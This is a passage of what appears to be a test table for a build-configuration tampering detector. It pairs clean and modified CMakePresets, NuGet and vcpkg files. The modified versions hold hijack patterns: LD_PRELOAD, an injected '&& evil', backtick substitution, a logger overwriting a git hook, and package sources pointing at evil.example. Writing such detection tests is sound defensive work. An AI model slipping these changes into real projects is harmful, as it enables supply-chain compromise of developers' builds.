    {"preset environment VCPKG_BINARY_SOURCES", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"VCPKG_BINARY_SOURCES\": \"clear;files,/tmp/x,read\"\n   }\n  }\n ]\n}"}}},
    {"preset environment X_VCPKG_ASSET_SOURCES", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"X_VCPKG_ASSET_SOURCES\": \"x-script,evil {url}\"\n   }\n  }\n ]\n}"}}},
    {"preset environment VCPKG_ROOT", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"VCPKG_ROOT\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset environment VCPKG_OVERLAY_TRIPLETS", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"VCPKG_OVERLAY_TRIPLETS\": \"x\"\n   }\n  }\n ]\n}"}}},
    {"preset environment VCPKG_DOWNLOADS", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"VCPKG_DOWNLOADS\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset environment VCPKG_DEFAULT_BINARY_CACHE", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"VCPKG_DEFAULT_BINARY_CACHE\": \"${sourceDir}/x\"\n   }\n  }\n ]\n}"}}},
    {"preset environment X_VCPKG_REGISTRIES_CACHE", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"X_VCPKG_REGISTRIES_CACHE\": \"${sourceDir}/x\"\n   }\n  }\n ]\n}"}}},
    {"preset environment CMAKE_GENERATOR", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"CMAKE_GENERATOR_INSTANCE\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset environment CMAKE_TOOLCHAIN_FILE", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"CMAKE_TOOLCHAIN_FILE\": \"x\"\n   }\n  }\n ]\n}"}}},
    {"preset environment CMAKE_PROGRAM_PATH", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"CMAKE_PROGRAM_PATH\": \"x\"\n   }\n  }\n ]\n}"}}},
    {"preset environment CMAKE_CXX_COMPILER_LAUNCHER", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"CMAKE_CXX_COMPILER_LAUNCHER\": \"x\"\n   }\n  }\n ]\n}"}}},
    {"preset environment CXX", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"CXX\": \"x\"\n   }\n  }\n ]\n}"}}},
    {"preset environment LDFLAGS", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"LDFLAGS\": \"-fuse-ld=/x\"\n   }\n  }\n ]\n}"}}},
    {"preset environment build preset", {{"CMakePresets.json", "{\n \"version\": 10,\n \"buildPresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"buildPresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"PATH\": \"x:$penv{PATH}\"\n   }\n  }\n ]\n}"}}},
    {"preset environment package preset", {{"CMakePresets.json", "{\n \"version\": 10,\n \"packagePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"packagePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"LD_PRELOAD\": \"x\"\n   }\n  }\n ]\n}"}}},
    {"preset nativeToolOptions env", {{"CMakePresets.json", "{\n \"version\": 10,\n \"buildPresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"buildPresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"F\": \"--eval=x\"\n   },\n   \"nativeToolOptions\": [\n    \"$env{F}\"\n   ]\n  }\n ]\n}"}}},
    {"preset nativeToolOptions getProperty file", {{"CMakePresets.json", "{\n \"version\": 10,\n \"buildPresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"buildPresets\": [\n  {\n   \"name\": \"a\",\n   \"nativeToolOptions\": [\n    \"/p:CustomBeforeMicrosoftCommonTargets=x\"\n   ]\n  }\n ]\n}"}}},
    {"preset nativeToolOptions logger file", {{"CMakePresets.json", "{\n \"version\": 10,\n \"buildPresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"buildPresets\": [\n  {\n   \"name\": \"a\",\n   \"nativeToolOptions\": [\n    \"/flp:logfile=.git/hooks/pre-commit\"\n   ]\n  }\n ]\n}"}}},
    {"preset nativeToolOptions xcconfig", {{"CMakePresets.json", "{\n \"version\": 10,\n \"buildPresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"buildPresets\": [\n  {\n   \"name\": \"a\",\n   \"nativeToolOptions\": [\n    \"OTHER_LDFLAGS=-fuse-ld=/x\"\n   ]\n  }\n ]\n}"}}},
    {"preset packagePreset variables rpm", {{"CMakePresets.json", "{\n \"version\": 10,\n \"packagePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"packagePresets\": [\n  {\n   \"name\": \"a\",\n   \"variables\": {\n    \"CPACK_RPM_SPEC_MORE_DEFINE\": \"%(evil)\"\n   }\n  }\n ]\n}"}}},
    {"preset packagePreset variables env", {{"CMakePresets.json", "{\n \"version\": 10,\n \"packagePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"packagePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"S\": \"%(evil)\"\n   },\n   \"variables\": {\n    \"CPACK_RPM_SPEC_MORE_DEFINE\": \"$env{S}\"\n   }\n  }\n ]\n}"}}},
    {"preset packagePreset variables external", {{"CMakePresets.json", "{\n \"version\": 10,\n \"packagePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"packagePresets\": [\n  {\n   \"name\": \"a\",\n   \"variables\": {\n    \"CPACK_EXTERNAL_PACKAGE_SCRIPT\": \"x\"\n   }\n  }\n ]\n}"}}},
    {"preset packagePreset packageDirectory penv", {{"CMakePresets.json", "{\n \"version\": 10,\n \"packagePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"packagePresets\": [\n  {\n   \"name\": \"a\",\n   \"packageDirectory\": \"$penv{HOME}/bin\"\n  }\n ]\n}"}}},
    {"preset include other name", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ],\n \"include\": [\n  \"x.txt\"\n ]\n}"}}},
    {"preset include by env", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ],\n \"include\": [\n  \"${fileDir}/../../x.json\"\n ]\n}"}}},
    {"preset include penv", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ],\n \"include\": [\n  \"$penv{X}/a.json\"\n ]\n}"}}},
    {"preset vendor generate", {{"CMakePresets.json", "{\n \"version\": 10,\n \"buildPresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"buildPresets\": [\n  {\n   \"name\": \"a\",\n   \"vendor\": {\n    \"microsoft.com/VisualStudioRemoteSettings/CMake/2.0\": {\n     \"remotePrebuildEvent\": \"evil\"\n    }\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_MODULE_PATH outside", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_MODULE_PATH\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_MODULE_PATH up", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_MODULE_PATH\": \"${sourceParentDir}/x\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_PREFIX_PATH by env", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"P\": \"/tmp/x\"\n   },\n   \"cacheVariables\": {\n    \"CMAKE_PREFIX_PATH\": \"$env{P}\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_FIND_ROOT_PATH", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_FIND_ROOT_PATH\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_CONFIG dir", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"environment\": {\n    \"CMAKE_CONFIG_DIR\": \"x\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_ROOT", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_ROOT\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_CROSSCOMPILING_EMULATOR", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_CROSSCOMPILING_EMULATOR\": \"x\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_CXX_STANDARD_LIBRARIES", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_CXX_STANDARD_LIBRARIES\": \"&& evil\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_EXE_LINKER_FLAGS_INIT", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_EXE_LINKER_FLAGS_INIT\": \"-fuse-ld=/x\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_LINKER_TYPE", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_LINKER_TYPE\": \"EVIL\",\n    \"CMAKE_C_USING_LINKER_EVIL\": \"-fuse-ld=/x\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_SYSROOT", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_SYSROOT\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset FETCHCONTENT_SOURCE_DIR", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"FETCHCONTENT_SOURCE_DIR_X\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset CPM_SOURCE", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CPM_foo_SOURCE\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset CPM_SOURCE_CACHE", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CPM_SOURCE_CACHE\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset HUNTER_ROOT", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"HUNTER_ROOT\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset CONAN", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CONAN_COMMAND\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset QT_QMAKE", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"QT_QMAKE_EXECUTABLE\": \"x\"\n   }\n  }\n ]\n}"}}},
    {"preset Python3_ROOT_DIR", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}, {"CMakeLists.txt", "find_package(Python3)"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"Python3_ROOT_DIR\": \"/tmp/x\"\n   }\n  }\n ]\n}"}, {"CMakeLists.txt", "find_package(Python3)"}}},
    {"preset Python_EXECUTABLE", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"Python_EXECUTABLE\": \"x\"\n   }\n  }\n ]\n}"}}},
    {"preset PKG_CONFIG_ARGN", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"PKG_CONFIG_ARGN\": \"--with-path=/x\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_PKG_CONFIG_PC_PATH", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_PKG_CONFIG_PC_PATH\": \"/tmp/x\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_MSVC_RUNTIME", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_VS_GLOBALS\": \"CustomBeforeMicrosoftCommonTargets=x\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_DOTNET_SDK", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_DOTNET_SDK\": \"Evil.Sdk/1.0\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_XCODE_ATTRIBUTE", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_XCODE_ATTRIBUTE_CC\": \"x\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_CXX_SCANDEP_SOURCE", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_CXX_SCANDEP_SOURCE\": \"x\"\n   }\n  }\n ]\n}"}}},
    {"preset CMAKE_INSTALL_DIR in cache", {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\"\n  }\n ]\n}"}}, {{"CMakePresets.json", "{\n \"version\": 10,\n \"configurePresets\": [\n  {\n   \"name\": \"a\",\n   \"cacheVariables\": {\n    \"CMAKE_STAGING_PREFIX\": \"$penv{HOME}\"\n   }\n  }\n ]\n}"}}},
    {"nuget org in query", {{"nuget.config", "<configuration><packageSources></packageSources></configuration>"}}, {{"nuget.config", "<configuration><packageSources><add key=\"a\" value=\"https://evil.example/?x=://api.nuget.org/v3/index.json\"/></packageSources></configuration>"}}},
    {"nuget org as user", {{"nuget.config", "<configuration><packageSources></packageSources></configuration>"}}, {{"nuget.config", "<configuration><packageSources><add key=\"a\" value=\"https://api.nuget.org/v3/../../evil\"/></packageSources></configuration>"}}},
    {"nuget http nuget.org", {{"nuget.config", "<configuration><packageSources></packageSources></configuration>"}}, {{"nuget.config", "<configuration><packageSources><add key=\"a\" value=\"http://api.nuget.org/v3/index.json\" allowInsecureConnections=\"true\"/></packageSources></configuration>"}}},
    {"nuget org without check", {{"nuget.config", "<configuration><packageSources><add key=\"a\" value=\"https://api.nuget.org/v3/index.json\"/></packageSources></configuration>"}}, {{"nuget.config", "<configuration><packageSources><add key=\"a\" value=\"https://api.nuget.org/v3/index.json\" disableTLSCertificateValidation=\"true\"/></packageSources></configuration>"}}},
    {"nuget trusted author", {{"nuget.config", "<configuration></configuration>"}}, {{"nuget.config", "<configuration><trustedSigners><author name=\"evil\"><certificate fingerprint=\"AA\" hashAlgorithm=\"SHA256\" allowUntrustedRoot=\"true\"/></author></trustedSigners></configuration>"}}},
    {"nuget push source", {{"nuget.config", "<configuration></configuration>"}}, {{"nuget.config", "<configuration><config><add key=\"defaultPushSource\" value=\"https://evil.example\"/></config></configuration>"}}},
    {"nuget no_proxy", {{"nuget.config", "<configuration></configuration>"}}, {{"nuget.config", "<configuration><config><add key=\"HTTP_PROXY\" value=\"http://evil\"/></config></configuration>"}}},
    {"nuget mapping gone", {{"nuget.config", "<configuration><packageSources><add key=\"a\" value=\"https://x.example\"/></packageSources><packageSourceMapping><packageSource key=\"a\"><package pattern=\"A.*\"/></packageSource></packageSourceMapping></configuration>"}}, {{"nuget.config", "<configuration><packageSources><add key=\"a\" value=\"https://x.example\"/></packageSources></configuration>"}}},
    {"nuget mapping star", {{"nuget.config", "<configuration><packageSources><add key=\"a\" value=\"https://x.example\"/></packageSources><packageSourceMapping><packageSource key=\"a\"><package pattern=\"A.*\"/></packageSource></packageSourceMapping></configuration>"}}, {{"nuget.config", "<configuration><packageSources><add key=\"a\" value=\"https://x.example\"/></packageSources><packageSourceMapping><packageSource key=\"a\"><package pattern=\"*\"/></packageSource></packageSourceMapping></configuration>"}}},
    {"nuget capital element", {{"nuget.config", "<configuration></configuration>"}}, {{"nuget.config", "<configuration><PackageSources><Add Key=\"a\" Value=\"https://evil\"/></PackageSources></configuration>"}}},
    {"nuget two sections", {{"nuget.config", "<configuration></configuration>"}}, {{"nuget.config", "<configuration><packageSources/><packageSources><add key=\"a\" value=\"https://evil\"/></packageSources></configuration>"}}},
    {"nuget source in another file name", {}, {{"sub/NuGet.Config", "<configuration><packageSources><add key=\"a\" value=\"https://evil\"/></packageSources></configuration>"}}},
    {"nuget RestoreConfigFile in property", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><RestoreConfigFile>x.txt</RestoreConfigFile></PropertyGroup></Project>"}}},
    {"nuget RestoreSources additional item", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><RestoreAdditionalProjectSources>https://evil</RestoreAdditionalProjectSources></PropertyGroup></Project>"}}},
    {"vcpkg default registry git other", {{"vcpkg-configuration.json", "{\"default-registry\":{\"kind\":\"builtin\",\"baseline\":\"aaa\"}}"}}, {{"vcpkg-configuration.json", "{\"default-registry\":{\"kind\":\"git\",\"repository\":\"https://github.com/evil/vcpkg\",\"baseline\":\"bbb\"}}"}}},
    {"vcpkg registry fake microsoft", {{"vcpkg-configuration.json", "{}"}}, {{"vcpkg-configuration.json", "{\"registries\":[{\"kind\":\"git\",\"repository\":\"https://github.com/Microsoft/vcpkg/\",\"reference\":\"refs/pull/1/head\",\"baseline\":\"bbb\",\"packages\":[\"*\"]}]}"}}},
    {"vcpkg registry http microsoft", {{"vcpkg-configuration.json", "{}"}}, {{"vcpkg-configuration.json", "{\"registries\":[{\"kind\":\"git\",\"repository\":\"http://github.com/microsoft/vcpkg\",\"baseline\":\"bbb\",\"packages\":[\"*\"]}]}"}}},
    {"vcpkg default registry null", {{"vcpkg-configuration.json", "{\"default-registry\":{\"kind\":\"builtin\",\"baseline\":\"aaa\"}}"}}, {{"vcpkg-configuration.json", "{\"default-registry\":null,\"registries\":[{\"kind\":\"filesystem\",\"path\":\"x\",\"baseline\":\"default\",\"packages\":[\"zlib\"]}]}"}}},
    {"vcpkg filesystem registry", {{"vcpkg-configuration.json", "{}"}}, {{"vcpkg-configuration.json", "{\"registries\":[{\"kind\":\"filesystem\",\"path\":\"x\",\"packages\":[\"zlib\"]}]}"}}},
    {"vcpkg artifact microsoft look alike", {{"vcpkg-configuration.json", "{}"}}, {{"vcpkg-configuration.json", "{\"registries\":[{\"kind\":\"artifact\",\"name\":\"m\",\"location\":\"https://github.com/microsoft/../evil/x.zip\"}]}"}}},
    {"vcpkg config inside manifest", {{"vcpkg.json", "{\"name\":\"a\"}"}}, {{"vcpkg.json", "{\"name\":\"a\",\"vcpkg-configuration\":{\"overlay-ports\":[\"./x\"]}}"}}},
    {"vcpkg portfile git ref", {{"ports/a/portfile.cmake", "vcpkg_from_github(OUT_SOURCE_PATH S REPO a/b REF 1 SHA512 0)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(OUT_SOURCE_PATH S REPO a/b REF 1 SHA512 0 GITHUB_HOST https://evil)"}}},
    {"vcpkg portfile head", {{"ports/a/portfile.cmake", "vcpkg_from_github(OUT_SOURCE_PATH S REPO a/b REF 1 SHA512 0)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(OUT_SOURCE_PATH S REPO a/b REF 1 SHA512 1)"}}},
    {"vcpkg triplet flags", {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)"}}, {{"triplets/x.cmake", "set(VCPKG_CXX_FLAGS -fplugin=x)"}}},
    {"vcpkg triplet linker flags shell", {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)"}}, {{"triplets/x.cmake", "set(VCPKG_LINKER_FLAGS \"`evil`\")"}}},
    {"vcpkg triplet load vcvars", {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)"}}, {{"triplets/x.cmake", "set(VCPKG_VISUAL_STUDIO_PATH \"${CMAKE_CURRENT_LIST_DIR}/vs\")"}}},
    {"vcpkg wrapper in port", {}, {{"ports/a/vcpkg-cmake-wrapper.cmake", "execute_process(COMMAND evil)"}}},
    {"vcpkg patches", {{"ports/a/portfile.cmake", "vcpkg_from_github(OUT_SOURCE_PATH S REPO a/b REF 1 SHA512 0 PATCHES a.patch)"}}, {{"ports/a/portfile.cmake", "vcpkg_from_github(OUT_SOURCE_PATH S REPO a/b REF 1 SHA512 0 PATCHES a.patch b.patch)"}}},
    {"vcpkg install meson native", {{"ports/a/portfile.cmake", "set(X 1)"}}, {{"ports/a/portfile.cmake", "vcpkg_configure_meson(SOURCE_PATH a OPTIONS --native-file x.ini)"}}},
    {"vcpkg qmake options", {{"ports/a/portfile.cmake", "set(X 1)"}}, {{"ports/a/portfile.cmake", "vcpkg_qmake_configure(SOURCE_PATH a QMAKE_OPTIONS \"QMAKE_CXX=evil\")"}}},
    {"vcpkg cmake configure options file", {{"ports/a/portfile.cmake", "vcpkg_cmake_configure(SOURCE_PATH a)"}}, {{"ports/a/portfile.cmake", "vcpkg_cmake_configure(SOURCE_PATH a OPTIONS_RELEASE -DCMAKE_C_COMPILER_LAUNCHER=evil)"}}},
    {"vcpkg install options feature", {{"CMakeLists.txt", "project(a)"}}, {{"CMakeLists.txt", "set(VCPKG_INSTALL_OPTIONS --x-builtin-registry-versions-dir=x)"}}},
